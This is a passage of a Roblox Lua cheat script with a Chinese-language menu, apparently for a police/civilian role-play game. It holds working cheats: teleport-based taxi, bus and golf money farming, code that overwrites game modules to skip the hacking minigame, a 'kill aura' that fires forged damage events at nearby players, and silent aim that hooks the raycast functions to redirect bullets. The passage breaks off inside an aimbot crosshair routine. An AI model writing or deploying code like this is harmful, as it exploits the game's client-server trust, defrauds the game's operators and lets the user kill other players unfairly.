        Callback = function(state)
            safeModeEnabled = state
            if state then
                local char = game.Players.LocalPlayer.Character
                if char then
                    local root = char:FindFirstChild("HumanoidRootPart")
                    if root then
                        originPos = root.Position
                    end
                end
                WindUI:Notify({ Title = "安全模式(出租车)", Content = "已开启，原点已记录", Duration = 3 })
            else
                WindUI:Notify({ Title = "安全模式(出租车)", Content = "已关闭", Duration = 2 })
            end
        end
    })

    _G.__taxiSafeMode = function() return safeModeEnabled end

    local lastDelayMode = "距离测算"
    FT:Dropdown({
        Title = "延迟模式",
        Values = {"随机时间", "距离测算"},
        Value = "距离测算",
        Callback = function(selected)
            delayMode = selected
            if selected == lastDelayMode then return end
            lastDelayMode = selected
            WindUI:Notify({ Title = "延迟模式", Content = "已切换至 " .. selected, Duration = 2 })
        end
    })

    local taxiFarmEnabled = false
    local lastTargetPos = nil

    FT:Toggle({
        Title = "出租车刷钱",
        Value = false,
        Callback = function(state)
            taxiFarmEnabled = state
            if state then
                lastTargetPos = nil
                WindUI:Notify({ Title = "出租车刷钱", Content = "已启动", Duration = 3 })
            end
        end
    })

    task.spawn(function()
        while true do
            if taxiFarmEnabled then
                local gameplay = workspace:FindFirstChild("Gameplay")
                local clientContent = nil
                if gameplay then
                    local entities = gameplay:FindFirstChild("Entities")
                    if entities then
                        clientContent = entities:FindFirstChild("ClientContent")
                    end
                end

                if clientContent and clientContent:IsA("Model") then
                    local part = clientContent.PrimaryPart or clientContent:FindFirstChildWhichIsA("BasePart")
                    if part then
                        local currentPos = part.Position
                        local char = game.Players.LocalPlayer.Character
                        if char then
                            local root = char:FindFirstChild("HumanoidRootPart")
                            if root then
                                local safeMode = _G.__taxiSafeMode and _G.__taxiSafeMode() or false
                                local targetChanged = (lastTargetPos == nil) or (currentPos - lastTargetPos).Magnitude > 5
                                if targetChanged then
                                    lastTargetPos = currentPos
                                    if safeMode then
                                        if originPos then
                                            _G.FlyTo(originPos)
                                            task.wait(0.6)
                                        end

                                        local distance = (originPos and (originPos - currentPos).Magnitude) or (root.Position - currentPos).Magnitude
                                        local totalWaitTime
                                        if delayMode == "随机时间" then
                                            if distance > 2000 then
                                                totalWaitTime = math.random(15, 45)
                                            else
                                                totalWaitTime = 15
                                            end
                                        elseif delayMode == "距离测算" then
                                            local minDist, maxDist = 2000, 6000
                                            local minTime, maxTime = 15, 45
                                            local clampedDist = math.max(minDist, math.min(maxDist, distance))
                                            local baseTime = minTime + (clampedDist - minDist) / (maxDist - minDist) * (maxTime - minTime)
                                            local float = math.random() * 2 - 1
                                            totalWaitTime = baseTime + float
                                            totalWaitTime = math.max(minTime, math.min(maxTime, totalWaitTime))
                                        end

                                        WindUI:Notify({
                                            Title = "检测到目标",
                                            Content = "距离 " .. math.floor(distance) .. " 米，等待 " .. math.floor(totalWaitTime) .. " 秒",
                                            Duration = 2
                                        })
                                        for i = math.floor(totalWaitTime), 1, -1 do
                                            if not taxiFarmEnabled or not safeMode then break end
                                            WindUI:Notify({
                                                Title = "倒计时",
                                                Content = "剩余 " .. i .. " 秒",
                                                Duration = 1
                                            })
                                            task.wait(1)
                                        end

                                        if taxiFarmEnabled and safeMode then
                                            _G.FlyTo(currentPos)
                                            task.wait(0.6)

                                            local recheckTime = 3
                                            local recheckElapsed = 0
                                            while recheckElapsed < recheckTime do
                                                if not taxiFarmEnabled or not safeMode then break end
                                                task.wait(0.5)
                                                recheckElapsed = recheckElapsed + 0.5
                                                local newPart = clientContent.PrimaryPart or clientContent:FindFirstChildWhichIsA("BasePart")
                                                if newPart then
                                                    local newPos = newPart.Position
                                                    if (newPos - currentPos).Magnitude > 5 then break end
                                                end
                                            end

                                            if taxiFarmEnabled and safeMode and recheckElapsed >= recheckTime then
                                                local recheckPart = clientContent.PrimaryPart or clientContent:FindFirstChildWhichIsA("BasePart")
                                                if recheckPart then
                                                    local recheckPos = recheckPart.Position
                                                    if (recheckPos - currentPos).Magnitude <= 5 then
                                                        _G.FlyTo(recheckPos)
                                                        WindUI:Notify({
                                                            Title = "出租车刷钱",
                                                            Content = "目标未变化，重新传送",
                                                            Duration = 2
                                                        })
                                                    end
                                                end
                                            end
                                        end
                                    else
                                        _G.FlyTo(currentPos)
                                        task.wait(1)
                                    end
                                else
                                    task.wait(0.5)
                                end
                            end
                        end
                    end
                    task.wait(0.5)
                else
                    task.wait(0.5)
                end
            else
                task.wait(1)
            end
        end
    end)
end)

do
    local busFarmEnabled = false
    local busArea        = nil

    local function getBusArea()
        local gameplay = workspace:FindFirstChild("Gameplay")
        if not gameplay then return nil end
        local entities = gameplay:FindFirstChild("Entities")
        if not entities then return nil end
        local clientContent = entities:FindFirstChild("ClientContent")
        if not clientContent then return nil end
        local children = clientContent:GetChildren()
        if #children == 0 then return nil end
        return children[1]:FindFirstChild("Area")
    end

    local function refreshBusArea()
        busArea = getBusArea()
    end

    if FT and type(FT.Toggle) == "function" then
        FT:Toggle({
            Title = "公交车刷钱",
            Value = false,
            Callback = function(state)
                busFarmEnabled = state
                if state then
                    refreshBusArea()
                    if busArea then
                        if WindUI and WindUI.Notify then
                            WindUI:Notify({ Title = "公交车刷钱", Content = "已启动", Duration = 3 })
                        end
                    else
                        if WindUI and WindUI.Notify then
                            WindUI:Notify({ Title = "公交车刷钱", Content = "未找到目标请接取任务", Duration = 3 })
                        end
                    end
                end
            end
        })
    end

    task.spawn(function()
        while true do
            if busFarmEnabled then
                if not busArea or not busArea.Parent then
                    busArea = getBusArea()
                    if not busArea then
                        task.wait(1)
                        continue
                    end
                end

                local char = game.Players.LocalPlayer.Character
                if not char then task.wait(1) continue end
                local root = char:FindFirstChild("HumanoidRootPart")
                local hum  = char:FindFirstChild("Humanoid")
                if not root or not hum then task.wait(1) continue end

                pcall(function()

                    if hum.Sit or hum.SeatPart then
                        hum.Sit = false
                        task.wait(0.15)
                    end

                    local areaCF = busArea.CFrame
                    local dest = (areaCF * CFrame.new(17.5, 3, 6.5)).Position
                    _G.FlyTo(dest)
                    task.wait(0.6)
                end)
                task.wait(5)
            else
                task.wait(1)
            end
        end
    end)
end

FT:Toggle({
    Title = "农民刷钱",
    Value = C.farmBot,
    Callback = function(s) C.farmBot = s end
})

run(function()
    local ps  = game:GetService("Players")
    local rep = game:GetService("ReplicatedStorage")
    local lp  = ps.LocalPlayer
    local fl = { autohk = false }

    local fw = lp:FindFirstChild("PlayerScripts")
    if fw then
        fw = fw:FindFirstChild("Framework")
    end

    local mods = {}
    if fw then
        pcall(function()
            mods.char = require(fw:FindFirstChild("Character"))
            local gr = rep:FindFirstChild(S_MODS)
            if gr then
                gr = gr:FindFirstChild("GameRules")
                if gr then
                    mods.gr = require(gr)
                end
            end
        end)
    end

    FT:Toggle({
        Title = "自动黑客小游戏",
        Default = false,
        Callback = function(v)
            fl.autohk = v
            if mods.gr then
                pcall(function()
                    mods.gr.disableHacking = fl.autohk
                    mods.gr.disableMinigames = fl.autohk
                end)
            end
            if mods.char then
                pcall(function()
                    mods.char.hackingMinigame = function() return fl.autohk end
                    mods.char.startMinigame = function() return fl.autohk end
                end)
            end
        end
    })
end)

local golfEnabled = false
FT:Toggle({ Title = "高尔夫刷钱", Value = false, Callback = function(s)
    golfEnabled = s
    if s then WindUI:Notify({Title="高尔夫刷钱", Content="已启动", Duration=2}) end
end })

task.spawn(function()
    local remote = rs:WaitForChild("Remote") and rs.Remote:FindFirstChild(S_PF)
    if not remote then return end

    local function findInPath(parts)
        local obj = workspace
        for _, name in ipairs(parts) do
            obj = obj and obj:FindFirstChild(name)
            if not obj then return nil end
        end
        return obj
    end

    local function getTarget() return findInPath({"Gameplay", "Entities", "Content", "_Flag", "FlagPole", "Part"}) end
    local function getMyPart() return findInPath({"Gameplay", "Entities", "Content", game.Players.LocalPlayer.Name}) end

    local function doShotAndSync()
        remote:InvokeServer(unpack({"miniGolf", "shot"}))
        task.wait(0.5)
        local target = getTarget()
        if target then
            _G.FlyTo(target.Position)
            task.wait(0.6)
        end
    end

    local function executeLobbyEvents()
        remote:InvokeServer(unpack({"miniGolf", "createLobby"}))
        task.wait(0.1)
        remote:InvokeServer(unpack({"miniGolf", "setLobbyBid", { bid = 500 }}))
        task.wait(0.1)
        remote:InvokeServer(unpack({"miniGolf", "setLobbyReady"}))
    end

    while true do
        if not golfEnabled then task.wait(1) continue end
        local ok = pcall(function()
            pcall(executeLobbyEvents)
            local target
            repeat task.wait(0.1); target = getTarget() until target
            task.wait(4)
            doShotAndSync()
            while true do
                task.wait(5)
                if not getTarget() then
                    task.wait(1)
                    pcall(executeLobbyEvents)
                    break
                end
                doShotAndSync()
            end
        end)
        if not ok then task.wait(1) end
    end
end)
FT:Divider({ Title = "" })
FT:Divider({ Title = "" })
FT:Divider({ Title = "" })
FT:Divider({ Title = "" })
FT:Divider({ Title = "" })
FT:Divider({ Title = "" })
    local QQYTab = DS:Tab({ Title = "战斗", Icon = "crosshairs" })
run = function(func) func() end
run(function()
    local Players    = game:GetService("Players")
    local RunService = game:GetService("RunService")
    local RepStorage = game:GetService("ReplicatedStorage")
    local Teams      = game:GetService("Teams")
    local Cam        = workspace.CurrentCamera
    local LocalPlayer = Players.LocalPlayer
    if not LocalPlayer then
        Players:GetPropertyChangedSignal("LocalPlayer"):Wait()
        LocalPlayer = Players.LocalPlayer
    end

    local RANGE         = 50
    local DAMAGE_FACTOR = 100
    local INTERVAL      = 0.01
    local IS_ENABLED    = false
    local ONLY_POLICE   = false
    local ONLY_CIVILIAN = false
    local CHECK_COMBAT  = false
    local CHECK_CORPSES = false
    local WALL_CHECK    = false
    local MAX_TARGETS   = 1
    local RemoteEvent = nil
    local PlayerFunc  = nil
    pcall(function()
        local remote = RepStorage:FindFirstChild(S_REMOTE)
        if remote then
            RemoteEvent = remote:FindFirstChild(S_PE)
            PlayerFunc = remote:FindFirstChild(S_PF)
        end
    end)

    if not RemoteEvent then
        pcall(function()
            RemoteEvent = RepStorage:WaitForChild("RemoteEvent", 5)
            if not RemoteEvent then
                RemoteEvent = RepStorage:FindFirstChildWhichIsA("RemoteEvent")
            end
        end)
    end

    if not RemoteEvent then
        return
    end

    local function getRootPart(player)
        if not player or typeof(player) ~= "Instance" then return nil end
        local char = player.Character
        if not char or not char.Parent then return nil end
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hum or hum.Health <= 0 then return nil end
        return char:FindFirstChild("HumanoidRootPart")
    end

    local function getHead(player)
        if not player or typeof(player) ~= "Instance" then return nil end
        local char = player.Character
        if not char or not char.Parent then return nil end
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hum or hum.Health <= 0 then return nil end
        return char:FindFirstChild("Head")
    end

    local function getHealth(player)
        if not player or not player.Character then return 0 end
        local hum = player.Character:FindFirstChildOfClass("Humanoid")
        return hum and hum.Health or 0
    end

    local function isInRange(pos1, pos2, range)
        return (pos1 - pos2).Magnitude <= range
    end

    local function isCorpse(character)
        if not character then return false end
        local humanoid = character:FindFirstChildOfClass("Humanoid")
        if humanoid then
            if humanoid.Health <= 0 then
                return true
            end
        end
        return false
    end

    local function rayVisible(targetPart)
        if not targetPart then return false end
        local origin    = Cam.CFrame.Position
        local dir       = targetPart.Position - origin
        local rayParams = RaycastParams.new()
        rayParams.FilterDescendantsInstances = {LocalPlayer.Character, Cam}
        rayParams.FilterType = Enum.RaycastFilterType.Exclude
        rayParams.IgnoreWater = true
        local hit = workspace:Raycast(origin, dir, rayParams)
        if hit and hit.Instance then
            return hit.Instance:IsDescendantOf(targetPart.Parent)
        end
        return true
    end

    local VISIBILITY_PARTS = {
        "Head",
        "UpperTorso", "Torso", "LowerTorso",
        "LeftUpperArm", "RightUpperArm",
        "LeftUpperLeg", "RightUpperLeg"
    }

    local function getVisiblePart(character)
        if not character then return nil end
        for _, name in ipairs(VISIBILITY_PARTS) do
            local part = character:FindFirstChild(name)
            if part and rayVisible(part) then
                return part
            end
        end
        return nil
    end

    local function isTargetAllowed(player)
        if not player then return false end
        if ONLY_POLICE then
            local team = player.Team
            if not team then return false end
            return team.Name == "Police"
        end

        if ONLY_CIVILIAN then
            local team = player.Team
            if not team then return false end
            return team.Name == "Civilian"
        end

        return true
    end

    local function isInCombat(player)
        if not player then return false end
        if player:GetAttribute("CombatMode") then
            return true
        end
        if player:GetAttribute("Pursuit") then
            return true
        end
        return false
    end

    local function canAttack(player)
        if not player then return false end
        if player == LocalPlayer then return false end
        if getHealth(player) <= 0 then return false end
        if player:GetAttribute("Arrested") then return false end
        if CHECK_CORPSES and isCorpse(player.Character) then return false end
        if CHECK_COMBAT then
            if not isInCombat(player) then return false end
        end
        if WALL_CHECK then
            local visPart = getVisiblePart(player.Character)
            if not visPart then return false end
        end

        return true
    end

    local lastAttack          = 0
    local heartbeatConnection = nil

    local function attackTarget(targetData)
        if not targetData then return end
        local myChar = LocalPlayer.Character
        if not myChar then return end
        local myRoot = myChar:FindFirstChild("HumanoidRootPart")
        if not myRoot then return end
        local myPos = myRoot.Position

        local char   = targetData.player and targetData.player.Character
        local head   = char and char:FindFirstChild("Head")
        local aimPos = nil
        local partName = "Head"

        if WALL_CHECK and char then

            local visPart = getVisiblePart(char)
            if visPart then
                aimPos = visPart.Position
                partName = visPart.Name
            end
        end

        if not aimPos then
            aimPos = head and head.Position or targetData.pos
            partName = "Head"
        end

        local attackData = {
            bodyParts = {{partName, 1}},
            shotCode = {
                myPos,
                (aimPos - myPos).Unit
            },
            pos = aimPos,
            target = targetData.player,
            damageFactor = DAMAGE_FACTOR,
            bulletProofTool = false
        }
        pcall(function()
            RemoteEvent:FireServer("damage", attackData)
        end)
    end

    local function onHeartbeat(deltaTime)
        if not IS_ENABLED then return end
        local now = tick()
        if now - lastAttack < INTERVAL then return end
        local myChar = LocalPlayer.Character
        if not myChar or not myChar.Parent then return end
        local myRoot = myChar:FindFirstChild("HumanoidRootPart")
        if not myRoot then return end
        local myPos = myRoot.Position

        local candidates = {}
        for _, player in ipairs(Players:GetPlayers()) do
            if player ~= LocalPlayer then
                if isTargetAllowed(player) and canAttack(player) then
                    local targetRoot = getRootPart(player)
                    if targetRoot then
                        local targetPos = targetRoot.Position
                        local dist      = (myPos - targetPos).Magnitude
                        if dist <= RANGE then
                            table.insert(candidates, {
                                player = player,
                                pos = targetPos,
                                distance = dist
                            })
                        end
                    end
                end
            end
        end

        if #candidates > 0 then

            table.sort(candidates, function(a, b)
                return a.distance < b.distance
            end)

            local count = math.min(MAX_TARGETS, #candidates)
            for i = 1, count do
                attackTarget(candidates[i])
            end
            lastAttack = now
        end
    end

    QQYTab:Toggle({
        Title = "杀戮光环",
        Default = false,
        Callback = function(Value)
            IS_ENABLED = Value
            if Value then
                if not heartbeatConnection then
                    heartbeatConnection = RunService.Heartbeat:Connect(onHeartbeat)
                end
            else
                if heartbeatConnection then
                    heartbeatConnection:Disconnect()
                    heartbeatConnection = nil
                end
            end
        end
    })
    QQYTab:Toggle({
        Title = "只攻击警察",
        Default = false,
        Callback = function(Value)
            ONLY_POLICE = Value
            if Value then
                ONLY_CIVILIAN = false
            end
        end
    })
    QQYTab:Toggle({
        Title = "只攻击平民",
        Default = false,
        Callback = function(Value)
            ONLY_CIVILIAN = Value
            if Value then
                ONLY_POLICE = false
            end
        end
    })
    QQYTab:Toggle({
        Title = "战斗检测",
        Default = false,
        Callback = function(Value)
            CHECK_COMBAT = Value
        end
    })
    QQYTab:Toggle({
        Title = "活体检测",
        Default = false,
        Callback = function(Value)
            CHECK_CORPSES = Value
        end
    })
    QQYTab:Toggle({
        Title = "墙壁检测",
        Default = false,
        Callback = function(Value)
            WALL_CHECK = Value
        end
    })
    QQYTab:Slider({
        Title = "攻击范围",
        Value = { Min = 10, Max = 500, Default = 50 },
        Callback = function(Value)
            RANGE = Value
        end
    })
    QQYTab:Slider({
        Title = "多目标攻击",
        Value = { Min = 1, Max = 5, Default = 1 },
        Callback = function(Value)
            MAX_TARGETS = math.floor(Value)
        end
    })
    LocalPlayer.CharacterAdded:Connect(function()
        lastAttack = 0
    end)

    if IS_ENABLED then
        heartbeatConnection = RunService.Heartbeat:Connect(onHeartbeat)
    end
end)
    QQYTab:Divider()
run = function(func) func() end
run(function()
    local Players           = game:GetService("Players")
    local LocalPlayer       = Players.LocalPlayer
    local Camera            = workspace.CurrentCamera
    local UserInputService  = game:GetService("UserInputService")
    local ReplicatedStorage = game:GetService("ReplicatedStorage")
    local RunService        = game:GetService("RunService")
    local CONFIG = {
        Enabled = false,
        FOV = 360,
        MaxDistance = 300,
        AimPart = "Head",
        ShowFOV = true,
        Color = "红色",
        FOVThickness = 2,
        CombatCheck = false,
        OnlyPolice = false,
        OnlyCivilian = false,
        WallCheck = false,
        CheckCorpses = false,
        IncludeNpc = false,
    }

    local ColorMap = {
        ["红色"] = Color3.fromRGB(255, 0, 0),
        ["黄色"] = Color3.fromRGB(255, 255, 0),
        ["绿色"] = Color3.fromRGB(0, 255, 0),
        ["蓝色"] = Color3.fromRGB(0, 150, 255),
        ["紫色"] = Color3.fromRGB(150, 0, 255),
        ["白色"] = Color3.fromRGB(255, 255, 255),
        ["黑色"] = Color3.fromRGB(0, 0, 0),
        ["彩虹色"] = Color3.fromRGB(255, 0, 0)
    }

    local function GetColor()
        if CONFIG.Color == "彩虹色" then
            local hue = (tick() % 5) / 5
            return Color3.fromHSV(hue, 1, 1)
        else
            return ColorMap[CONFIG.Color] or Color3.fromRGB(255, 0, 0)
        end
    end

    local FOVring = Drawing.new("Circle")
    FOVring.Visible = false
    FOVring.Thickness = CONFIG.FOVThickness
    FOVring.Color = GetColor()
    FOVring.Filled = false
    FOVring.Radius = CONFIG.FOV
    FOVring.NumSides = 64
    FOVring.Position = Vector2.new(Camera.ViewportSize.X / 2, Camera.ViewportSize.Y / 2)

    local function UpdateFOV()
        local center = Vector2.new(Camera.ViewportSize.X / 2, Camera.ViewportSize.Y / 2)
        FOVring.Position = center
        FOVring.Radius = CONFIG.FOV
        FOVring.Thickness = CONFIG.FOVThickness
        FOVring.Color = GetColor()
        FOVring.Visible = CONFIG.ShowFOV and CONFIG.Enabled
    end

    local function IsEnemyInCombat(player)
        if not CONFIG.CombatCheck then return true end
        if not player then return false end
        local character = player.Character
        if not character then return false end
        if player:GetAttribute("CombatMode") then
            return true
        end

        if player:GetAttribute("Pursuit") then
            return true
        end

        return false
    end

    local function IsTargetAllowed(player)
        if not CONFIG.OnlyPolice and not CONFIG.OnlyCivilian then
            return true
        end

        local team = player.Team
        if not team then return false end
        local teamName = team.Name
        if CONFIG.OnlyPolice and CONFIG.OnlyCivilian then
            return teamName == "Police" or teamName == "Civilian"
        elseif CONFIG.OnlyPolice then
            return teamName == "Police"
        elseif CONFIG.OnlyCivilian then
            return teamName == "Civilian"
        end

        return true
    end

    local function IsAlive(player)
        if not player then return false end
        local character = player.Character
        if not character then return false end
        local hum = character:FindFirstChild("Humanoid")
        if not hum then return false end
        if hum.Health <= 0 then return false end
        return true
    end

    local function IsCorpse(character)
        if not character then return false end
        local humanoid = character:FindFirstChildOfClass("Humanoid")
        if humanoid then
            if humanoid.Health <= 0 then
                return true
            end
        end
        return false
    end

    -- 可见性检测：对单个部件做射线
    local function rayVisible(targetPart)
        if not targetPart then return false end
        local origin    = Camera.CFrame.Position
        local dir       = targetPart.Position - origin
        local rayParams = RaycastParams.new()
        rayParams.FilterDescendantsInstances = {LocalPlayer.Character, Camera}
        rayParams.FilterType = Enum.RaycastFilterType.Exclude
        rayParams.IgnoreWater = true
        local hit = workspace:Raycast(origin, dir, rayParams)
        if hit and hit.Instance then
            return hit.Instance:IsDescendantOf(targetPart.Parent)
        end
        return true
    end

    -- 多部位可见性检测：任意部位可见即算可见
    local VISIBILITY_PARTS = {
        "Head",
        "UpperTorso", "Torso", "LowerTorso",
        "LeftUpperArm", "RightUpperArm",
        "LeftLowerArm", "RightLowerArm",
        "LeftUpperLeg", "RightUpperLeg",
        "LeftLowerLeg", "RightLowerLeg"
    }

    local function hasVisiblePart(character)
        if not character then return false end
        for _, name in ipairs(VISIBILITY_PARTS) do
            local part = character:FindFirstChild(name)
            if part and rayVisible(part) then
                return true
            end
        end
        return false
    end

    -- 统一的目标选择：玩家 + 可选 NPC，共用全部配置
    local function getBestTarget()
        if not Camera or not Camera.ViewportSize then return nil end
        local best     = nil
        local bestFOV  = CONFIG.FOV
        local mousePos = Vector2.new(Camera.ViewportSize.X / 2, Camera.ViewportSize.Y / 2)

        -- 构建候选列表：玩家角色 + （可选）NPC 模型
        local candidates = {}
        local playerChars = {}

        for _, player in pairs(Players:GetPlayers()) do
            if player ~= LocalPlayer then
                local char = player.Character
                if char then
                    playerChars[char] = true
                    table.insert(candidates, {
                        character = char,
                        player = player,
                    })
                end
            end
        end

        if CONFIG.IncludeNpc then
            for _, model in pairs(workspace:GetChildren()) do
                if model:IsA("Model") and not playerChars[model] then
                    local hum = model:FindFirstChildOfClass("Humanoid")
                    if hum then
                        table.insert(candidates, {
                            character = model,
                            player = nil,
                        })
                    end
                end
            end
        end

        for _, cand in ipairs(candidates) do
            local character = cand.character
            local player    = cand.player

            -- 活体/存活
            local hum = character:FindFirstChildOfClass("Humanoid")
            if not hum or hum.Health <= 0 then continue end
            if CONFIG.CheckCorpses and IsCorpse(character) then continue end

            -- 玩家专属过滤
            if player then
                if not IsTargetAllowed(player) then continue end
                if not IsEnemyInCombat(player) then continue end
            end

            -- 墙壁检测
            if CONFIG.WallCheck and not hasVisiblePart(character) then continue end

            -- 瞄准部位
            local targetPart = character:FindFirstChild(CONFIG.AimPart)
            if not targetPart then
                targetPart = character:FindFirstChild("HumanoidRootPart")
            end
            if not targetPart then continue end

            local pos  = targetPart.Position
            local dist = (pos - Camera.CFrame.Position).Magnitude
            if dist > CONFIG.MaxDistance then continue end

            local screenPos, onScreen = Camera:WorldToScreenPoint(pos)
            if not onScreen or screenPos.Z < 0 then continue end

            local fov = (Vector2.new(screenPos.X, screenPos.Y) - mousePos).Magnitude
            if fov < bestFOV then
                bestFOV = fov
                best = pos
            end
        end

        return best
    end

    local function findVU25()
        if _G.v_u_25 then return _G.v_u_25 end
        local env = getfenv()
        if env.v_u_25 then return env.v_u_25 end
        local modules = ReplicatedStorage:FindFirstChild(S_MODS)
        if modules then
            local algo = modules:FindFirstChild("Algorithms")
            if algo then
                local success, result = pcall(require, algo)
                if success and result then return result end
            end
        end
        for i = 1, 100 do
            local name, value = debug.getupvalue(function() end, i)
            if name == "v_u_25" or name == "v25" then
                return value
            end
        end
        return nil
    end

    local v_u_25 = findVU25()
    if v_u_25 and v_u_25.raycastVisible then
        local oldRaycast = v_u_25.raycastVisible
        v_u_25.raycastVisible = function(origin, direction, params)
            if CONFIG.Enabled and origin and direction then
                local isMyWeapon = false
                if LocalPlayer.Character then
                    local root = LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
                    if root and (origin - root.Position).Magnitude < 15 then
                        isMyWeapon = true
                    end
                end
                if isMyWeapon then
                    local target = getBestTarget()
                    if target then
                        local newDir = (target - origin).Unit * direction.Magnitude
                        return oldRaycast(origin, newDir, params)
                    end
                end
            end
            return oldRaycast(origin, direction, params)
        end
    end

    pcall(function()
        if workspace.Raycast then
            local oldRaycast = workspace.Raycast
            workspace.Raycast = function(origin, direction, params)
                if CONFIG.Enabled and origin and direction then
                    local isMyWeapon = false
                    if LocalPlayer.Character then
                        local root = LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
                        if root and (origin - root.Position).Magnitude < 15 then
                            isMyWeapon = true
                        end
                    end
                    if isMyWeapon then
                        local target = getBestTarget()
                        if target then
                            local newDir = (target - origin).Unit * direction.Magnitude
                            return oldRaycast(origin, newDir, params)
                        end
                    end
                end
                return oldRaycast(origin, direction, params)
            end
        end
    end)

    pcall(function()
        if workspace.FindPartOnRay then
            local oldFind = workspace.FindPartOnRay
            workspace.FindPartOnRay = function(ray, ignoreList)
                if CONFIG.Enabled and ray then
                    local isMyWeapon = false
                    local origin     = ray.Origin
                    if LocalPlayer.Character then
                        local root = LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
                        if root and (origin - root.Position).Magnitude < 15 then
                            isMyWeapon = true
                        end
                    end
                    if isMyWeapon then
                        local target = getBestTarget()
                        if target then
                            local newDir = (target - origin).Unit * ray.Direction.Magnitude
                            local newRay = Ray.new(origin, newDir)
                            return oldFind(newRay, ignoreList)
                        end
                    end
                end
                return oldFind(ray, ignoreList)
            end
        end
    end)

    RunService.RenderStepped:Connect(UpdateFOV)
    QQYTab:Toggle({
        Title = "启用子弹追踪",
        Default = false,
        Callback = function(state)
            CONFIG.Enabled = state
            UpdateFOV()
        end
    })
    QQYTab:Toggle({
        Title = "NPC追踪",
        Default = false,
        Callback = function(state)
            CONFIG.IncludeNpc = state
        end
    })
    QQYTab:Toggle({
        Title = "战斗检测",
        Default = false,
        Callback = function(state)
            CONFIG.CombatCheck = state
        end
    })
    QQYTab:Toggle({
        Title = "活体检测",
        Default = false,
        Callback = function(state)
            CONFIG.CheckCorpses = state
        end
    })
    QQYTab:Toggle({
        Title = "墙壁检测",
        Default = false,
        Callback = function(state)
            CONFIG.WallCheck = state
        end
    })
    QQYTab:Toggle({
        Title = "只追踪警察",
        Default = false,
        Callback = function(state)
            CONFIG.OnlyPolice = state
        end
    })
    QQYTab:Toggle({
        Title = "只追踪平民",
        Default = false,
        Callback = function(state)
            CONFIG.OnlyCivilian = state
        end
    })
    QQYTab:Toggle({
        Title = "显示FOV圈",
        Default = true,
        Callback = function(state)
            CONFIG.ShowFOV = state
            UpdateFOV()
        end
    })
    QQYTab:Slider({
        Title = "子追范围(FOV)",
        Value = {Min = 30, Max = 500, Default = 360},
        Increment = 10,
        Callback = function(value)
            CONFIG.FOV = value
            UpdateFOV()
        end
    })
    QQYTab:Slider({
        Title = "子追距离",
        Value = {Min = 50, Max = 800, Default = 300},
        Increment = 25,
        Callback = function(value)
            CONFIG.MaxDistance = value
        end
    })
    QQYTab:Slider({
        Title = "FOV圈厚度",
        Value = {Min = 1, Max = 5, Default = 2},
        Increment = 1,
        Callback = function(value)
            CONFIG.FOVThickness = value
            UpdateFOV()
        end
    })
    QQYTab:Dropdown({
        Title = "子追部位",
        Values = {"头部 (Head)", "身体 (HumanoidRootPart)"},
        Multi = false,
        Default = "头部 (Head)",
        Callback = function(value)
            if value == "头部 (Head)" then
                CONFIG.AimPart = "Head"
            elseif value == "身体 (HumanoidRootPart)" then
                CONFIG.AimPart = "HumanoidRootPart"
            end
        end
    })
    QQYTab:Dropdown({
        Title = "颜色选择",
        Values = {"红色", "黄色", "绿色", "蓝色", "紫色", "白色", "黑色", "彩虹色"},
        Value = "红色",
        Callback = function(value)
            CONFIG.Color = value
            UpdateFOV()
        end
    })
end)
local about = DS:Tab({ Title = "自瞄", Icon = "crosshairs" })
local run = function(func) func() end
run(function()
    local Players    = game:GetService("Players")
    local RunService = game:GetService("RunService")
    local Teams      = game:GetService("Teams")
    local plr        = Players.LocalPlayer
    local Cam        = workspace.CurrentCamera

    local Settings = {
        Aimbot = false,
        Prediction = false,
        TeamCheck = false,
        WallCheck = false,
        ShowFOV = false,
        ShowCrosshair = false,
        ShowTraceLine = false,
        CheckCorpses = false,
        FriendCheck = false,
        OnlyPolice = false,
        OnlyCivilian = false,
        CombatCheck = false,
        NPCTarget = false,
        FOV = 50,
        Smoothness = 1,
        TargetMode = "准心最近",
        TargetPart = "头",
        Color = "红色",
        FOVThickness = 2
    }

    local ColorMap = {
        ["红色"] = Color3.fromRGB(255, 0, 0),
        ["黄色"] = Color3.fromRGB(255, 255, 0),
        ["绿色"] = Color3.fromRGB(0, 255, 0),
        ["蓝色"] = Color3.fromRGB(0, 150, 255),
        ["紫色"] = Color3.fromRGB(150, 0, 255),
        ["白色"] = Color3.fromRGB(255, 255, 255),
        ["黑色"] = Color3.fromRGB(0, 0, 0),
        ["彩虹色"] = Color3.fromRGB(255, 0, 0)
    }

    local function GetColor()
        if Settings.Color == "彩虹色" then
            local hue = (tick() % 5) / 5
            return Color3.fromHSV(hue, 1, 1)
        else
            return ColorMap[Settings.Color] or Color3.fromRGB(255, 0, 0)
        end
    end

    local FOVring = Drawing.new("Circle")
    FOVring.Visible = false
    FOVring.Thickness = Settings.FOVThickness
    FOVring.Color = GetColor()
    FOVring.Filled = false
    FOVring.Radius = Settings.FOV
    FOVring.NumSides = 64
    FOVring.Position = Vector2.new(Cam.ViewportSize.X / 2, Cam.ViewportSize.Y / 2)

    local function UpdateFOV()
        local center = Vector2.new(Cam.ViewportSize.X / 2, Cam.ViewportSize.Y / 2)
        FOVring.Position = center
        FOVring.Radius = Settings.FOV
        FOVring.Thickness = Settings.FOVThickness
        FOVring.Color = GetColor()
        FOVring.Visible = Settings.ShowFOV and Settings.Aimbot
    end

    local Crosshair = {
        Top = Drawing.new("Line"),
        Bottom = Drawing.new("Line"),
        Left = Drawing.new("Line"),
        Right = Drawing.new("Line"),
        Center = Drawing.new("Line")
    }

    local crosshairSize = 15
    local gap           = 5
    for _, line in pairs(Crosshair) do
        line.Visible = false
        line.Color = GetColor()
        line.Thickness = 2
        line.Transparency = 1
    end

    local function UpdateCrosshair()
        local center = Vector2.new(Cam.ViewportSize.X / 2, Cam.ViewportSize.Y / 2)
        local color  = GetColor()
        Crosshair.Top.From = Vector2.new(center.X, center.Y - gap)
        Crosshair.Top.To = Vector2.new(center.X, center.Y - gap - crosshairSize)
        Crosshair.Top.Color = color
        Crosshair.Top.Visible = Settings.ShowCrosshair
        Crosshair.Bottom.From = Vector2.new(center.X, center.Y + gap)
        Crosshair.Bottom.To = Vector2.new(center.X, center.Y + gap + crosshairSize)
        Crosshair.Bottom.Color = color
        Crosshair.Bottom.Visible = Settings.ShowCrosshair
        Crosshair.Left.From = Vector2.new(center.X - gap, center.Y)
